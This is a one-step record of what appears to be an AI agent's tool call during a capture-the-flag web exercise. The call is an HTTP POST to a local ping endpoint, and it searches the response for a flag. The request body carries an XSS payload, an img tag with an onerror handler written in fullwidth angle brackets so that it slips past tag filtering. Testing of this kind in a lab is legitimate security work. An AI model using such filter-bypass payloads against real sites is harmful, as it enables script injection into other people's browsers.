# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with fullwidth tags in h1; use_browser next if raw response confirms echo without strip","directly_call_identifier":"test_fullwidth_tag_browser_render","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"ip_address=127.0.0.1\n2 packets transmitted, 2 received, 0% packet loss\n＜img src=x onerror=alert(1)＞","content-type":"application/x-www-form-urlencoded","method":"POST","regexp-match":"flag\\{|＜|＞|alert|script","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"}}
```

